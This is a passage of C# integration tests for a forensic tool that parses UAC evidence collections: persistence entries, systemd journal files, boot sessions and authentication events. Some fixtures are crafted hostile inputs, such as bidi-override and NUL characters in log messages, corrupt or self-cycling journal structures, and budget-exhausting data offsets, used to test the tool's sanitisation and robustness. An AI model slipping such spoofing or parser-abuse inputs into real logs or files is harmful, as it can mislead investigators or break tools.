                if (c == null || c.UacEvidence == null || !c.UacEvidence.IsUac)
                    throw new InvalidOperationException("UAC evidence was not detected.");
                string persistenceCsv = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacPersistenceCsv);
                if (!File.Exists(persistenceCsv))
                    throw new InvalidOperationException("Canonical persistence CSV was not created.");
                string csv = File.ReadAllText(persistenceCsv);
                if (csv.IndexOf("cron", StringComparison.Ordinal) < 0 ||
                    csv.IndexOf("systemd-service", StringComparison.Ordinal) < 0 ||
                    csv.IndexOf("ssh-authorized-key", StringComparison.Ordinal) < 0 ||
                    csv.IndexOf("launchd-daemon", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("One or more persistence mechanisms were not derived: " + csv);
                if (csv.IndexOf(publicKeyMaterial, StringComparison.Ordinal) >= 0)
                    throw new InvalidOperationException("Full SSH public key material leaked into canonical persistence CSV.");

                string evidenceIndex = File.ReadAllText(CaseManager.ResolveArtifactPath(c, ArtifactNames.UacEvidenceIndexCsv));
                string[] evidenceRows = evidenceIndex.Split(new string[] { "\r\n", "\n" }, StringSplitOptions.RemoveEmptyEntries);
                string binaryPlistRow = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("com.example.binary.plist", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(binaryPlistRow) ||
                    binaryPlistRow.IndexOf("\"normalized-source\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Valid binary plist was not normalized: " + (binaryPlistRow ?? "(missing)"));
                string corruptPlistRow = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("com.example.corrupt.plist", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(corruptPlistRow) ||
                    corruptPlistRow.IndexOf("\"indexed-raw\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Corrupt binary plist was not retained as indexed-raw: " + (corruptPlistRow ?? "(missing)"));

                FactStore store = FactStore.BuildFromCase(c);
                if (store == null || store.Facts == null)
                    throw new InvalidOperationException("Fact Store was not built.");
                Fact cron = store.Facts.FirstOrDefault(x => x.Source == UacPersistenceNormalizer.SourceName &&
                    HasEntity(x, "TaskName", "update-agent") &&
                    HasEntity(x, "User", "root"));
                if (cron == null || !HasEntity(cron, "CommandLine", "/usr/local/bin/update-agent --quiet"))
                    throw new InvalidOperationException("Cron fact or command entity missing.");

                Fact systemd = store.Facts.FirstOrDefault(x => x.Source == UacPersistenceNormalizer.SourceName &&
                    HasEntity(x, "ServiceName", "update-agent.service"));
                if (systemd == null || !HasEntity(systemd, "Path", "/opt/update-agent/bin/agent"))
                    throw new InvalidOperationException("systemd fact or executable path missing.");
                if (!string.Equals(systemd.CollectionStep, "Persistence", StringComparison.Ordinal))
                    throw new InvalidOperationException("systemd fact provenance step missing.");
                if (!string.Equals(systemd.Action, "PersistenceConfigurationObserved", StringComparison.Ordinal))
                    throw new InvalidOperationException("systemd fact action mismatch.");

                Fact ssh = store.Facts.FirstOrDefault(x => x.Source == UacPersistenceNormalizer.SourceName &&
                    HasEntity(x, "User", "alice") &&
                    x.EntityRefs.Any(e => e.Type == "Hash" && e.Value.StartsWith("SHA256:", StringComparison.Ordinal)));
                if (ssh == null)
                    throw new InvalidOperationException("SSH authorized-key fingerprint fact missing.");

                Fact launchd = store.Facts.FirstOrDefault(x => x.Source == UacPersistenceNormalizer.SourceName &&
                    HasEntity(x, "ServiceName", "com.example.sync"));
                if (launchd == null || !HasEntity(launchd, "Path", "/Library/Example/sync"))
                    throw new InvalidOperationException("launchd fact or program path missing.");
                if (launchd.ParserNote.IndexOf("does not by itself prove execution", StringComparison.OrdinalIgnoreCase) < 0)
                    throw new InvalidOperationException("Facts-only parser note missing.");
                Fact binaryLaunchd = store.Facts.FirstOrDefault(x => x.Source == UacPersistenceNormalizer.SourceName &&
                    HasEntity(x, "ServiceName", "com.example.binary"));
                if (binaryLaunchd == null || !HasEntity(binaryLaunchd, "Path", "/Library/Example/binary-sync") ||
                    !HasEntity(binaryLaunchd, "CommandLine", "/Library/Example/binary-sync --daemon"))
                    throw new InvalidOperationException("Binary launchd plist fact was not normalized.");
                return true;
            }
            catch (Exception ex)
            {
                throw new InvalidOperationException("UAC persistence integration test failed: " + (ex.Message ?? ""), ex);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_journal_derives_header_and_boot_facts()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_journal_" + Guid.NewGuid().ToString("N"));
            try
            {
                string journalDir = Path.Combine(dir, "[root]", "var", "log", "journal",
                    "202122232425262728292a2b2c2d2e2f");
                string liveSystemDir = Path.Combine(dir, "live_response", "system");
                Directory.CreateDirectory(journalDir);
                Directory.CreateDirectory(liveSystemDir);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-27 01:00:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-27 01:00:00 +0000 INF Operating system: linux\r\n" +
                    "2026-07-27 01:00:00 +0000 INF Hostname: UAC-JOURNAL-01\r\n",
                    new UTF8Encoding(false));

                var header = new byte[272];
                Encoding.ASCII.GetBytes("LPKSHHRH").CopyTo(header, 0);
                BitConverter.GetBytes((uint)2).CopyTo(header, 8);
                BitConverter.GetBytes((uint)(8 | 16)).CopyTo(header, 12);
                header[16] = 2;
                for (int i = 0; i < 16; i++)
                {
                    header[24 + i] = (byte)(0x10 + i);
                    header[40 + i] = (byte)(0x20 + i);
                    header[56 + i] = (byte)(0x40 + i);
                    header[72 + i] = (byte)(0x60 + i);
                }
                BitConverter.GetBytes((ulong)272).CopyTo(header, 88);
                BitConverter.GetBytes((ulong)0).CopyTo(header, 96);
                BitConverter.GetBytes((ulong)25).CopyTo(header, 144);
                BitConverter.GetBytes((ulong)5).CopyTo(header, 152);
                BitConverter.GetBytes((ulong)105).CopyTo(header, 160);
                BitConverter.GetBytes((ulong)101).CopyTo(header, 168);
                DateTime epoch = new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc);
                DateTime first = new DateTime(2026, 7, 27, 0, 0, 0, DateTimeKind.Utc);
                DateTime last = new DateTime(2026, 7, 27, 1, 0, 0, DateTimeKind.Utc);
                BitConverter.GetBytes((ulong)((first - epoch).Ticks / 10)).CopyTo(header, 184);
                BitConverter.GetBytes((ulong)((last - epoch).Ticks / 10)).CopyTo(header, 192);
                File.WriteAllBytes(Path.Combine(journalDir, "system.journal"), header);
                File.WriteAllBytes(Path.Combine(journalDir, "corrupt.journal~"),
                    Encoding.ASCII.GetBytes("LPKSHHRH"));

                string bootId = new string('a', 32);
                File.WriteAllText(Path.Combine(liveSystemDir, "journalctl_--list-boots.txt"),
                    "-1 " + bootId + " Mon 2026-07-27 00:00:00 UTC\u2014Mon 2026-07-27 01:00:00 UTC\r\n",
                    new UTF8Encoding(false));

                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                if (c == null || c.UacEvidence == null || !c.UacEvidence.IsUac)
                    throw new InvalidOperationException("UAC journal evidence was not detected.");
                string journalCsvPath = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacJournalFilesCsv);
                string bootCsvPath = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacBootSessionsCsv);
                if (!File.Exists(journalCsvPath) || !File.Exists(bootCsvPath))
                    throw new InvalidOperationException("Journal canonical CSVs were not created.");
                string journalCsv = File.ReadAllText(journalCsvPath);
                if (journalCsv.IndexOf("\"archived\"", StringComparison.Ordinal) < 0 ||
                    journalCsv.IndexOf("compressed-zstd|compact", StringComparison.Ordinal) < 0 ||
                    journalCsv.IndexOf(",25,5,101,105,", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Journal header fields were not derived: " + journalCsv +
                        "; warnings=" + string.Join(" | ", c.LoadWarnings.ToArray()));
                string bootCsv = File.ReadAllText(bootCsvPath);
                if (bootCsv.IndexOf(bootId, StringComparison.Ordinal) < 0 ||
                    bootCsv.IndexOf("2026-07-27T00:00:00.0000000Z", StringComparison.Ordinal) < 0 ||
                    bootCsv.IndexOf("\"utc-parsed\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Boot session fields were not derived: " + bootCsv);

                string evidenceIndex = File.ReadAllText(CaseManager.ResolveArtifactPath(c, ArtifactNames.UacEvidenceIndexCsv));
                string[] evidenceRows = evidenceIndex.Split(new string[] { "\r\n", "\n" }, StringSplitOptions.RemoveEmptyEntries);
                string validJournal = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("system.journal", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(validJournal) ||
                    validJournal.IndexOf("\"metadata-source\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Valid journal was not marked metadata-source.");
                string corruptJournal = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("corrupt.journal~", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(corruptJournal) ||
                    corruptJournal.IndexOf("\"indexed-raw\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Corrupt journal was not retained as indexed-raw.");
                string bootSource = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("journalctl_--list-boots.txt", StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(bootSource) ||
                    bootSource.IndexOf("\"normalized-source\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Boot-list source was not marked normalized-source.");

                FactStore store = FactStore.BuildFromCase(c);
                Fact journalFact = store.Facts.FirstOrDefault(x =>
                    x.Source == UacJournalFileNormalizer.SourceName &&
                    HasEntity(x, "MachineId", "202122232425262728292a2b2c2d2e2f"));
                if (journalFact == null || !HasEntity(journalFact, "BootId", "404142434445464748494a4b4c4d4e4f"))
                    throw new InvalidOperationException("Journal header fact entities missing.");
                if (journalFact.ParserNote.IndexOf("individual journal entries remain raw", StringComparison.OrdinalIgnoreCase) < 0)
                    throw new InvalidOperationException("Journal scope parser note missing.");
                Fact bootFact = store.Facts.FirstOrDefault(x =>
                    x.Source == UacBootSessionNormalizer.SourceName && HasEntity(x, "BootId", bootId));
                if (bootFact == null || bootFact.Time.Year != 2026 ||
                    !string.Equals(bootFact.Action, "BootSessionObserved", StringComparison.Ordinal))
                    throw new InvalidOperationException("Boot-session fact missing.");
                return true;
            }
            catch (Exception ex)
            {
                throw new InvalidOperationException("UAC journal integration test failed: " + (ex.Message ?? ""), ex);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static ulong JournalUsec(int year, int month, int day, int hour, int minute, int second)
        {
            DateTime epoch = new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc);
            DateTime value = new DateTime(year, month, day, hour, minute, second, DateTimeKind.Utc);
            return (ulong)((value - epoch).Ticks / 10L);
        }

        private static List<SyntheticJournalWriter.EntrySpec> BuildJournalEntryFixture()
        {
            var list = new List<SyntheticJournalWriter.EntrySpec>();
            ulong t1 = JournalUsec(2026, 6, 1, 10, 0, 0);
            ulong t2 = JournalUsec(2026, 6, 1, 10, 1, 0);
            ulong t3 = JournalUsec(2026, 6, 1, 10, 2, 0);
            ulong t4 = JournalUsec(2026, 6, 1, 10, 3, 0);
            ulong t5 = JournalUsec(2026, 6, 1, 10, 4, 0);
            ulong t6 = JournalUsec(2026, 6, 1, 10, 5, 0);
            ulong t7 = JournalUsec(2026, 6, 1, 10, 6, 0);

            list.Add(MakeEntry(1, t1, "sshd", "111",
                "Accepted password for alice from 203.0.113.5 port 5000 ssh2"));
            list.Add(MakeEntry(2, t2, "sshd-session", "112",
                "Failed password for root from 198.51.100.9 port 22 ssh2"));
            list.Add(MakeEntry(3, t3, "sudo", "113",
                "bob : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/bin/id"));
            list.Add(MakeEntry(4, t4, "useradd", "1", "new user: name=audit-user"));
            var noisy = MakeEntry(5, t5, "random-daemon", "99", "background noise");
            noisy.Fields["PRIORITY"] = "6";
            list.Add(noisy);
            var err = MakeEntry(6, t6, "random-service", "1", "disk error");
            err.Fields["PRIORITY"] = "2";
            list.Add(err);
            list.Add(MakeEntry(7, t7, "cron", "1", "message with bidi"));
            list[6].Fields["MESSAGE"] = "cron \u202Etest\U000E0001";
            return list;
        }

        private static SyntheticJournalWriter.EntrySpec MakeEntry(ulong seq, ulong realtime, string id, string pid, string message)
        {
            var entry = new SyntheticJournalWriter.EntrySpec();
            entry.Seqnum = seq;
            entry.RealtimeUsec = realtime;
            entry.Fields["MESSAGE"] = message;
            entry.Fields["SYSLOG_IDENTIFIER"] = id;
            entry.Fields["_PID"] = pid;
            entry.Fields["PRIORITY"] = "6";
            entry.Fields["_TRANSPORT"] = "syslog";
            return entry;
        }

        private static bool AnalyzeFolder_uac_native_journal_parses_events_and_auth()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_native_journal_" + Guid.NewGuid().ToString("N"));
            string compactOnlyCleanup = null;
            string dualDirCleanup = null;
            string deriveOut = null;
            CaseData c = null, compactCase = null, dual = null;
            try
            {
                string journalDir = Path.Combine(dir, "[root]", "var", "log", "journal", "deadbeef");
                Directory.CreateDirectory(journalDir);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-06-01 10:00:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-06-01 10:00:00 +0000 INF Operating system: linux\r\n" +
                    "2026-06-01 10:00:00 +0000 INF Hostname: UAC-JNATIVE-01\r\n",
                    new UTF8Encoding(false));

                List<SyntheticJournalWriter.EntrySpec> entries = BuildJournalEntryFixture();
                ulong tail = entries[entries.Count - 1].RealtimeUsec;
                byte[] regular = SyntheticJournalWriter.BuildRegular(entries, tail);
                string journalPath = Path.Combine(journalDir, "system.journal");
                File.WriteAllBytes(journalPath, regular);
                JournalReadResult probe = UacJournalReader.Read(journalPath, null, 20);
                if (probe.Entries.Count < 7 || probe.Entries[0].Fields.Count == 0)
                    throw new InvalidOperationException("reader probe resolved=" + probe.Entries.Count.ToString(CultureInfo.InvariantCulture) +
                        " fields0=" + (probe.Entries.Count > 0 ? probe.Entries[0].Fields.Count.ToString(CultureInfo.InvariantCulture) : "0") +
                        " invalid=" + probe.InvalidItems.ToString(CultureInfo.InvariantCulture) +
                        " rej=" + (probe.RejectionReason ?? "") + " discovered=" + probe.DiscoveredEntries.ToString(CultureInfo.InvariantCulture));

                deriveOut = Path.Combine(Path.GetTempPath(), "ircol_native_derive_" + Guid.NewGuid().ToString("N"));
                var deriveWarnings = new List<string>();
                UacArtifactCsvDeriver.DeriveInto(dir, deriveOut, deriveWarnings);
                c = CaseManager.LoadCaseFromFolder(dir);
                if (c == null || c.UacEvidence == null || !c.UacEvidence.IsUac)
                    throw new InvalidOperationException("UAC case not detected");

                string eventsCsv = Path.Combine(deriveOut, ArtifactNames.UacJournalEventsCsv);
                string authCsv = Path.Combine(deriveOut, ArtifactNames.UacAuthEventsCsv);
                if (!File.Exists(eventsCsv))
                    throw new InvalidOperationException("events csv missing; warnings=" + string.Join(" | ", deriveWarnings.ToArray()));
                if (!File.Exists(authCsv))
                    throw new InvalidOperationException("auth csv missing; warnings=" + string.Join(" | ", deriveWarnings.ToArray()));

                string eventsText = File.ReadAllText(eventsCsv);
                string expectedTime = new DateTime(2026, 6, 1, 10, 0, 0, DateTimeKind.Utc).ToString("o", CultureInfo.InvariantCulture);
                if (eventsText.IndexOf(expectedTime, StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("missing expected TimeUtc in events: " + eventsText);
                int eventRows = CountCsvDataRows(eventsCsv);
                if (eventRows != 6)
                    throw new InvalidOperationException("expected 6 journal event rows, got " + eventRows.ToString(CultureInfo.InvariantCulture) + ": " + eventsText);
                if (eventsText.IndexOf("random-daemon", StringComparison.Ordinal) >= 0)
                    throw new InvalidOperationException("random-daemon should be excluded");
                if (eventsText.IndexOf("random-service", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("priority-only row missing");
                if (eventsText.IndexOf("cron", StringComparison.OrdinalIgnoreCase) < 0)
                    throw new InvalidOperationException("cron journal row missing after bidi sanitization");
                if (eventsText.IndexOf("\u202E", StringComparison.Ordinal) >= 0)
                    throw new InvalidOperationException("bidi characters not sanitized in events csv");
                if (eventsText.IndexOf("\uFFFD", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("expected replacement char in sanitized message");

                string authText = File.ReadAllText(authCsv);
                int authRows = CountCsvDataRows(authCsv);
                if (authRows != 3)
                    throw new InvalidOperationException("expected 3 auth rows, got " + authRows.ToString(CultureInfo.InvariantCulture) + ": " + authText);
                if (authText.IndexOf(expectedTime, StringComparison.Ordinal) < 0 &&
                    authText.IndexOf("2026-06-01T10:00:00", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("auth TimeUtc missing: " + authText);
                if (!JournalSelfTests.AuthCsvHasJournalOriginLabelPublic(authCsv, authText))
                    throw new InvalidOperationException("auth journal Origin column missing: " +
                        authText.Substring(0, Math.Min(600, authText.Length)));

                string evidenceIndex = File.ReadAllText(CaseManager.ResolveArtifactPath(c, ArtifactNames.UacEvidenceIndexCsv));
                string journalEvidenceRow = evidenceIndex.Split(new string[] { "\r\n", "\n" }, StringSplitOptions.RemoveEmptyEntries)
                    .FirstOrDefault(x => x.IndexOf("system.journal", StringComparison.OrdinalIgnoreCase) >= 0) ?? "";
                if (journalEvidenceRow.IndexOf("\"normalized-source\"", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("journal evidence status: " + journalEvidenceRow);

                string compactDir = Path.Combine(dir, "compact_collection", "[root]", "var", "log", "journal", "cafebabe");
                Directory.CreateDirectory(compactDir);
                byte[] compact = SyntheticJournalWriter.BuildCompact(entries, tail);
                File.WriteAllBytes(Path.Combine(compactDir, "user.journal"), compact);
                string compactOnly = Path.Combine(Path.GetTempPath(), "ircol_uac_native_compact_" + Guid.NewGuid().ToString("N"));
                compactOnlyCleanup = compactOnly;
                Directory.CreateDirectory(compactOnly);
                File.Copy(Path.Combine(dir, "uac.log"), Path.Combine(compactOnly, "uac.log"));
                CopyDirectory(Path.Combine(dir, "compact_collection"), compactOnly);
                compactCase = CaseManager.LoadCaseFromFolder(compactOnly);
                string compactEvents = CaseManager.ResolveArtifactPath(compactCase, ArtifactNames.UacJournalEventsCsv);
                if (!File.Exists(compactEvents) || CountCsvDataRows(compactEvents) < 6)
                    throw new InvalidOperationException("compact journal events missing or short");

                string dualDir = Path.Combine(Path.GetTempPath(), "ircol_uac_native_dual_" + Guid.NewGuid().ToString("N"));
                dualDirCleanup = dualDir;
                Directory.CreateDirectory(Path.Combine(dualDir, "[root]", "var", "log"));
                File.Copy(Path.Combine(dir, "uac.log"), Path.Combine(dualDir, "uac.log"));
                CopyDirectory(journalDir, Path.Combine(dualDir, "[root]", "var", "log", "journal", "deadbeef"));
                File.WriteAllText(Path.Combine(dualDir, "[root]", "var", "log", "auth.log"),
                    "Jun  1 10:00:00 host sshd[9]: Accepted password for alice from 203.0.113.5 port 5000 ssh2\r\n",
                    new UTF8Encoding(false));
                dual = CaseManager.LoadCaseFromFolder(dualDir);
                string dualAuth = CaseManager.ResolveArtifactPath(dual, ArtifactNames.UacAuthEventsCsv);
                string dualEvents = CaseManager.ResolveArtifactPath(dual, ArtifactNames.UacJournalEventsCsv);
                if (!File.Exists(dualEvents) || !File.Exists(dualAuth))
                    throw new InvalidOperationException("dual collection artifacts missing");
                if (CountCsvDataRows(dualAuth) != 4)
                    throw new InvalidOperationException("dual auth row count expected 4 (text plus all journal auth rows)");
                string dualAuthText = File.ReadAllText(dualAuth);
                if (!JournalSelfTests.AuthCsvHasJournalOriginLabelPublic(dualAuth, dualAuthText))
                    throw new InvalidOperationException("dual collection must retain labeled journal auth rows: " +
                        dualAuthText.Substring(0, Math.Min(600, dualAuthText.Length)));
                if (dualAuthText.IndexOf("SshLoginFailed", StringComparison.Ordinal) < 0 ||
                    dualAuthText.IndexOf("198.51.100.9", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("dual collection must keep journal failed-login row");

                return true;
            }
            catch (Exception ex)
            {
                throw new InvalidOperationException("native journal test: " + (ex.Message ?? ""), ex);
            }
            finally
            {
                try { if (c != null) CaseManager.RemoveCase(c); } catch { }
                try { if (compactCase != null) CaseManager.RemoveCase(compactCase); } catch { }
                try { if (dual != null) CaseManager.RemoveCase(dual); } catch { }
                if (!string.IsNullOrEmpty(deriveOut)) TryDeleteDir(deriveOut);
                TryDeleteDir(dir);
                if (!string.IsNullOrEmpty(compactOnlyCleanup)) TryDeleteDir(compactOnlyCleanup);
                if (!string.IsNullOrEmpty(dualDirCleanup)) TryDeleteDir(dualDirCleanup);
            }
        }

        private static void CopyDirectory(string source, string dest)
        {
            string sourceFull = Path.GetFullPath(source).TrimEnd(Path.DirectorySeparatorChar, '/', '\\');
            string destFull = Path.GetFullPath(dest);
            foreach (string file in Directory.GetFiles(sourceFull, "*", SearchOption.AllDirectories))
            {
                string rel = file.Substring(sourceFull.Length).TrimStart(Path.DirectorySeparatorChar, '/', '\\');
                string target = Path.Combine(destFull, rel);
                Directory.CreateDirectory(Path.GetDirectoryName(target));
                File.Copy(file, target, true);
            }
        }

        private static int CountCsvDataRows(string csvPath)
        {
            if (string.IsNullOrEmpty(csvPath) || !File.Exists(csvPath))
                return 0;
            string[] lines = File.ReadAllLines(csvPath);
            return lines.Length > 1 ? lines.Length - 1 : 0;
        }

        private static bool UacJournalReader_synthetic_edge_cases()
        {
            string tempFile = null, compressedPath = null, badFlagPath = null, arenaPath = null, onlinePath = null, cyclePath = null;
            try
            {
                List<SyntheticJournalWriter.EntrySpec> entries = BuildJournalEntryFixture();
                tempFile = Path.Combine(Path.GetTempPath(), "jn_" + Guid.NewGuid().ToString("N") + ".journal");
                File.WriteAllBytes(tempFile, SyntheticJournalWriter.BuildRegular(entries, entries[entries.Count - 1].RealtimeUsec));

                byte[] compressedBytes = SyntheticJournalWriter.BuildRegular(
                    new List<SyntheticJournalWriter.EntrySpec>
                    {
                        MakeEntry(1, JournalUsec(2026, 1, 1, 0, 0, 0), "sshd", "1", "test")
                    }, JournalUsec(2026, 1, 1, 0, 0, 0));
                compressedBytes[272 + 1] = 4;
                compressedPath = Path.Combine(Path.GetTempPath(), "jn_comp_" + Guid.NewGuid().ToString("N") + ".journal");
                File.WriteAllBytes(compressedPath, compressedBytes);
                JournalReadResult probeAll = UacJournalReader.Read(tempFile, null, 50);
                if (probeAll.Entries.Count < 7)
                    throw new InvalidOperationException("edge probe entries=" + probeAll.Entries.Count + " rej=" + probeAll.RejectionReason);
                int probeAccept = 0;
                foreach (JournalParsedEntry probeEntry in probeAll.Entries)
                {
                    if (probeEntry.Fields.Count == 0)
                        throw new InvalidOperationException("edge probe empty fields seq=" + probeEntry.Seqnum.ToString(CultureInfo.InvariantCulture));
                    if (UacJournalEventDeriver.AcceptJournalEventEntry(probeEntry))
                        probeAccept++;
                }
                if (probeAccept < 6)
                    throw new InvalidOperationException("edge probe accept=" + probeAccept.ToString(CultureInfo.InvariantCulture));

                JournalReadResult compressed = UacJournalReader.Read(compressedPath, null, 10);
                if (compressed.CompressedFieldCount <= 0)
                    throw new InvalidOperationException("compressed count=" + compressed.CompressedFieldCount.ToString(CultureInfo.InvariantCulture));

                byte[] badFlag = SyntheticJournalWriter.BuildCorruptUnknownFlag(entries);
                badFlagPath = Path.Combine(Path.GetTempPath(), "jn_flag_" + Guid.NewGuid().ToString("N") + ".journal");
                File.WriteAllBytes(badFlagPath, badFlag);
                JournalReadResult flagResult = UacJournalReader.Read(badFlagPath, null, 10);
                if (string.IsNullOrEmpty(flagResult.RejectionReason))
                    return false;

                byte[] arenaBad = SyntheticJournalWriter.BuildWithHooks(delegate(SyntheticJournalWriter.BuilderHooks h)
                {
                    h.Entries.Add(MakeEntry(1, JournalUsec(2026, 1, 1, 0, 0, 0), "sshd", "1", "ok"));
                    h.ArenaSizeOverride = 1024L * 1024L;
                }, false);
                arenaPath = Path.Combine(Path.GetTempPath(), "jn_arena_" + Guid.NewGuid().ToString("N") + ".journal");
                File.WriteAllBytes(arenaPath, arenaBad);
                JournalReadResult arenaResult = UacJournalReader.Read(arenaPath, null, 5);
                if (arenaResult.Entries.Count < 1)
                    return false;

                ulong tailRealtime = entries[entries.Count - 1].RealtimeUsec;
                byte[] onlineBytes = SyntheticJournalWriter.BuildWithZeroChainSlot(entries, tailRealtime, 0);
                onlinePath = Path.Combine(Path.GetTempPath(), "jn_online_" + Guid.NewGuid().ToString("N") + ".journal");
                File.WriteAllBytes(onlinePath, onlineBytes);
                JournalReadResult onlineResult = UacJournalReader.Read(onlinePath, null, 50);
                if (onlineResult.Entries.Count < entries.Count - 1)
                    throw new InvalidOperationException("online zero slot entries=" + onlineResult.Entries.Count.ToString(CultureInfo.InvariantCulture));

                byte[] cycleBytes = SyntheticJournalWriter.BuildWithHooks(delegate(SyntheticJournalWriter.BuilderHooks h)
                {
                    for (int ei = 0; ei < entries.Count; ei++)
                        h.Entries.Add(entries[ei]);
                    h.TailRealtimeUsec = tailRealtime;
                    h.EntryArrayPointsToSelf = true;
                }, false);
                cyclePath = Path.Combine(Path.GetTempPath(), "jn_cycle_" + Guid.NewGuid().ToString("N") + ".journal");
                File.WriteAllBytes(cyclePath, cycleBytes);
                JournalReadResult cycleResult = UacJournalReader.Read(cyclePath, null, 50);
                if (cycleResult.Entries.Count < 7)
                    throw new InvalidOperationException("entry-array cycle entries=" + cycleResult.Entries.Count.ToString(CultureInfo.InvariantCulture));

                var filterFixture = new List<SyntheticJournalWriter.EntrySpec>();
                ulong sshdBase = JournalUsec(2026, 3, 1, 10, 0, 0);
                for (int si = 0; si < 3; si++)
                    filterFixture.Add(MakeEntry((ulong)(si + 1), sshdBase + (ulong)si,
                        "sshd", "22", "Accepted password for filter" + si.ToString(CultureInfo.InvariantCulture)));
                ulong noiseBase = JournalUsec(2026, 3, 2, 0, 0, 0);
                for (int ni = 0; ni < 5000; ni++)
                    filterFixture.Add(MakeEntry((ulong)(ni + 100), noiseBase + (ulong)ni,
                        "random-daemon", "99", "noise " + ni.ToString(CultureInfo.InvariantCulture)));
                string filterPath = Path.Combine(Path.GetTempPath(), "jn_filter_" + Guid.NewGuid().ToString("N") + ".journal");
                File.WriteAllBytes(filterPath, SyntheticJournalWriter.BuildRegular(filterFixture, noiseBase + 4999));
                JournalReadResult filterResult = UacJournalReader.Read(filterPath, UacJournalEventDeriver.AcceptJournalEventEntry, 100);
                if (filterResult.Entries.Count != 3)
                    throw new InvalidOperationException("predicate filter accepted=" + filterResult.Entries.Count.ToString(CultureInfo.InvariantCulture));
                TryDeleteFile(filterPath);

                byte[] nulValue = Encoding.UTF8.GetBytes("Accepted password for a\0hidden");
                string nulPath = Path.Combine(Path.GetTempPath(), "jn_nul_" + Guid.NewGuid().ToString("N") + ".journal");
                File.WriteAllBytes(nulPath, SyntheticJournalWriter.BuildEntryWithNulInField("MESSAGE", nulValue));
                JournalReadResult nulResult = UacJournalReader.Read(nulPath, null, 1);
                if (nulResult.Entries.Count != 1 || !nulResult.Entries[0].Fields.ContainsKey("MESSAGE"))
                    throw new InvalidOperationException("nul message missing");
                string nulMessage;
                nulResult.Entries[0].Fields.TryGetValue("MESSAGE", out nulMessage);
                if (nulMessage == null || nulMessage.IndexOf('\uFFFD') < 0)
                    throw new InvalidOperationException("nul message not sanitized: " + (nulMessage ?? ""));
                TryDeleteFile(nulPath);

                string repeatPath = Path.Combine(Path.GetTempPath(), "jn_repeat_" + Guid.NewGuid().ToString("N") + ".journal");
                File.WriteAllBytes(repeatPath,
                    SyntheticJournalWriter.BuildSingleEntryWithRepeatedDataOffset(1024, "MESSAGE", "cached once", false));
                var repeatSw = System.Diagnostics.Stopwatch.StartNew();
                JournalReadResult repeatResult = UacJournalReader.Read(repeatPath, null, 1);
                repeatSw.Stop();
                if (repeatSw.ElapsedMilliseconds >= 2000)
                    throw new InvalidOperationException("repeat data read ms=" + repeatSw.ElapsedMilliseconds.ToString(CultureInfo.InvariantCulture));
                if (repeatResult.Entries.Count != 1 || !repeatResult.Entries[0].Fields.ContainsKey("MESSAGE"))
                    throw new InvalidOperationException("repeat data field missing");
                TryDeleteFile(repeatPath);

                UacJournalReader.TestMaxItemResolutionsOverride = 8;
                try
                {
                    string truncPath = Path.Combine(Path.GetTempPath(), "jn_trunc_" + Guid.NewGuid().ToString("N") + ".journal");
                    File.WriteAllBytes(truncPath,
                        SyntheticJournalWriter.BuildSingleEntryWithRepeatedDataOffset(32, "MESSAGE", "x", false));
                    string truncDir = Path.Combine(Path.GetTempPath(), "jn_truncdir_" + Guid.NewGuid().ToString("N"));
                    Directory.CreateDirectory(Path.Combine(truncDir, "[root]", "var", "log", "journal", "zz"));
                    File.WriteAllText(Path.Combine(truncDir, "uac.log"),
                        "2026-06-01 00:00:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                        "2026-06-01 00:00:00 +0000 INF Hostname: TRUNC\r\n",
                        new UTF8Encoding(false));
                    File.Copy(truncPath, Path.Combine(truncDir, "[root]", "var", "log", "journal", "zz", "system.journal"));
                    string truncOut = Path.Combine(Path.GetTempPath(), "jn_trunc_out_" + Guid.NewGuid().ToString("N"));
                    var truncWarnings = new List<string>();
                    UacArtifactCsvDeriver.DeriveInto(truncDir, truncOut, truncWarnings);
                    if (!truncWarnings.Any(w => w.IndexOf("budget", StringComparison.OrdinalIgnoreCase) >= 0 ||
                        w.IndexOf("truncat", StringComparison.OrdinalIgnoreCase) >= 0))
                        throw new InvalidOperationException("work budget truncation warning missing");
                    TryDeleteDir(truncOut);
                    TryDeleteDir(truncDir);
                    TryDeleteFile(truncPath);
                }
                finally
                {
